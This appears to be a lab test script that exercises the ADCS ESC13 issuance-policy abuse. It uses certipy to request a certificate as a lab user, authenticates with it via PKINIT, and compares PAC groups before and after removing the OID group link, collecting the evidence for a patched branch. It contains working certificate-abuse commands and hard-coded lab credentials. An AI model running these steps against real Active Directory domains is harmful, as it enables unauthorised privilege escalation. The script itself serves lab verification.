#!/usr/bin/env bash
# Item 36 (ESC13): certipy req output, the linked group in the PAC, PKINIT with
# an already-issued certificate after the OID link is removed, and the DC01
# verify script's "published ESC13 template" line.
set -uo pipefail
BR="${BR:-patched-3932}"
. "$(dirname "$0")/lib.sh"
OUT="$EVID/36-$BR"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
push "$DC01_NAME" r3/ps/r3-24-dc-oid-link.ps1
push "$DC01_NAME" ps/2A-05-verify-ldap.ps1
: > "$OUT/run.log"
oid() { local a="$1" t="$2"; gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-24-dc-oid-link.ps1' -Action '$a' -Tag '$t'" | tail -5; pull "$DC01_NAME" "C:\\lab\\export\\r3-oidlink-$t.txt" "$OUT/oidlink-$t.txt"; }

log "alice attributes and template state"
kali "certipy account -u alice@lab.local -p 'P@ssw0rd-alice' -dc-ip 10.0.0.10 -ns 10.0.0.10 -user alice read > alice-read.txt 2>&1"
kali "grep -aiE 'mail|userPrincipalName' alice-read.txt | head -4" | tee -a "$OUT/run.log"
oid show 36-before | tee -a "$OUT/run.log"

log "request ESC13-IssuancePolicy as alice"
for i in 1 2 3; do
    kali "timeout 180 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template ESC13-IssuancePolicy -out esc13 > esc13-req.txt 2>&1; echo RC=\$? >> esc13-req.txt"
    kali "grep -q 'Successfully requested certificate' esc13-req.txt" >/dev/null 2>&1 && break
    if kali "grep -qE '80094812|SUBJECT_EMAIL_REQUIRED' esc13-req.txt" >/dev/null 2>&1; then
        log "  alice has no mail; setting it (2A/ESC3 helper)"
        push "$DC01_NAME" w3b12/ps/w3b12-44-dc01-alice-mail.ps1
        gc "$DC01_NAME" 120000 -Command "& 'C:\lab\w3b12-44-dc01-alice-mail.ps1'" | tail -6 | tee -a "$OUT/run.log"
    fi
    sleep 60
done
kali "grep -aE 'Request ID|Successfully|Got certificate|error|Error' esc13-req.txt | head -8" | tee -a "$OUT/run.log"
cert_inspect esc13
kali "grep -aE -A4 'Certificate Policies|1.3.6.1.4.1.311.21.8' esc13-cert.txt | head -20" | tee -a "$OUT/run.log"

log "auth and PAC groups (before link removal)"
auth_pfx esc13.pfx esc13-before -username alice -domain lab.local
kali "cp /tmp/r3/$BR/esc13-before.ccache esc13-before.ccache 2>/dev/null; KRB5CCNAME=/tmp/r3/$BR/esc13-before.ccache (describeTicket.py esc13-before.ccache > esc13-before-groups.txt 2>&1 || impacket-describeTicket esc13-before.ccache > esc13-before-groups.txt 2>&1 || echo 'NO_DESCRIBETICKET' > esc13-before-groups.txt); cat esc13-before-groups.txt | grep -aiE 'Group|RID|1108|1110' | head -10" | tee -a "$OUT/run.log"

kdc_events 36-before 5

log "remove the OID link, PKINIT with the SAME certificate"
oid clear 36-clear | tee -a "$OUT/run.log"
auth_pfx esc13.pfx esc13-after -username alice -domain lab.local
kali "KRB5CCNAME=/tmp/r3/$BR/esc13-after.ccache (describeTicket.py esc13-after.ccache > esc13-after-groups.txt 2>&1 || impacket-describeTicket esc13-after.ccache > esc13-after-groups.txt 2>&1 || echo 'NO_DESCRIBETICKET' > esc13-after-groups.txt); cat esc13-after-groups.txt | grep -aiE 'Group|RID|1108|1110' | head -10" | tee -a "$OUT/run.log"
kdc_events 36-after 5
oid restore 36-restore | tee -a "$OUT/run.log"

log "DC01 verify script: the published ESC13 line"
gc "$DC01_NAME" 180000 -Command "& 'C:\lab\2A-05-verify-ldap.ps1'" > "$OUT/verify-ldap.txt" 2>&1
grep -aiE 'ESC13|published' "$OUT/verify-ldap.txt" | head -10 | tee -a "$OUT/run.log"

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item36 ESC13, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- request ---"; grep -aE 'Request ID|Successfully|Got certificate' "$OUT/kali/esc13-req.txt" 2>/dev/null
  echo "--- certificate policies ---"; grep -aE -A4 'Certificate Policies|1.3.6.1.4.1.311.21.8' "$OUT/kali/esc13-cert.txt" 2>/dev/null | head -14
  echo "--- link ---"; grep -aE 'link_' "$OUT"/oidlink-36-*.txt 2>/dev/null
  echo "--- auth before/after ---"; summary_auth "$OUT/kali/esc13-before.txt"; echo "[after]"; summary_auth "$OUT/kali/esc13-after.txt"
  echo "--- PAC groups before ---"; cat "$OUT/kali/esc13-before-groups.txt" 2>/dev/null | head -12
  echo "--- PAC groups after ---"; cat "$OUT/kali/esc13-after-groups.txt" 2>/dev/null | head -12
  echo "--- verify script ---"; grep -aiE 'ESC13|published' "$OUT/verify-ldap.txt" 2>/dev/null | head -8
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM36_DONE"
